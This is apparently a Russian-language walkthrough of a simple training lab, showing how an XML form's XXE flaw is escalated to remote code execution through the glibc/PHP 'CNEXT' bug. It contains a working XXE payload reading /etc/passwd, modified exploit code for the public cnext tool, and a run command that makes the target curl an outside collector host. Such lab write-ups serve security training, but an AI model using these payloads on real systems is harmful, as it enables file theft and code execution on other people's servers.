
# XXE-лаба

**Краткое описание:**

Лаба максимально простая, создана для абуза **glibc**, который приводит к **RCE** через **XXE**, если версия PHP ниже 8.3.7

**Сложность:**

* Easy

**Уязвимости:**

* XXE, LFI, RCE

**Описание прохождения:**

Нас встречает обычная формочка, которая отправляет сообщение в формате **XML**. По началу хотел сделать blind-отправку, но инструмент неидеален для такого случая, а на его перезапись ушло бы явно много времени, т.к абуз не из лёгких :)) Можно отправить базовый пэйлоад по типу

```
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY s SYSTEM "file:///etc/passwd">]>
<root><message>&s;</message></root>
```

И убедиться, что всё работает. Далее нужно будет воспользоваться инструментом cnext https://github.com/ambionics/cnext-exploits/tree/main, отредачить его код под **XML-отправку** и получить **RCE**. Для начала в `cnext-exploit.py` нужно переписать функцию `send` на 
```
def send(self, path: str) -> Response:
        headers = {
            "Content-Type": "application/xml"
        }
        xml_data = f"""<?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE foo [<!ENTITY s SYSTEM "{path}">]>
            <root>
                <message>&s;</message>
            </root>
            """
        return self.session.post(self.url, data=xml_data, headers=headers)
```

Далее меняем регулярку на правильный парсинг ответа:
```
def download(self, path: str) -> bytes:
        path = f"php://filter/convert.base64-encode/resource={path}"
        response = self.send(path)
        data = response.re.search(b"Your message has been delivered: (.*)", flags=re.S).group(1)
        return base64.decode(data)
```

И также меняем `filters = "|".join(filters)` на `filters = "/".join(filters)`

Запускаем

`python3 cnext-exploit.py -s 5 http://127.0.0.1/process.php "curl https://g2xorw44.requestrepo.com/"`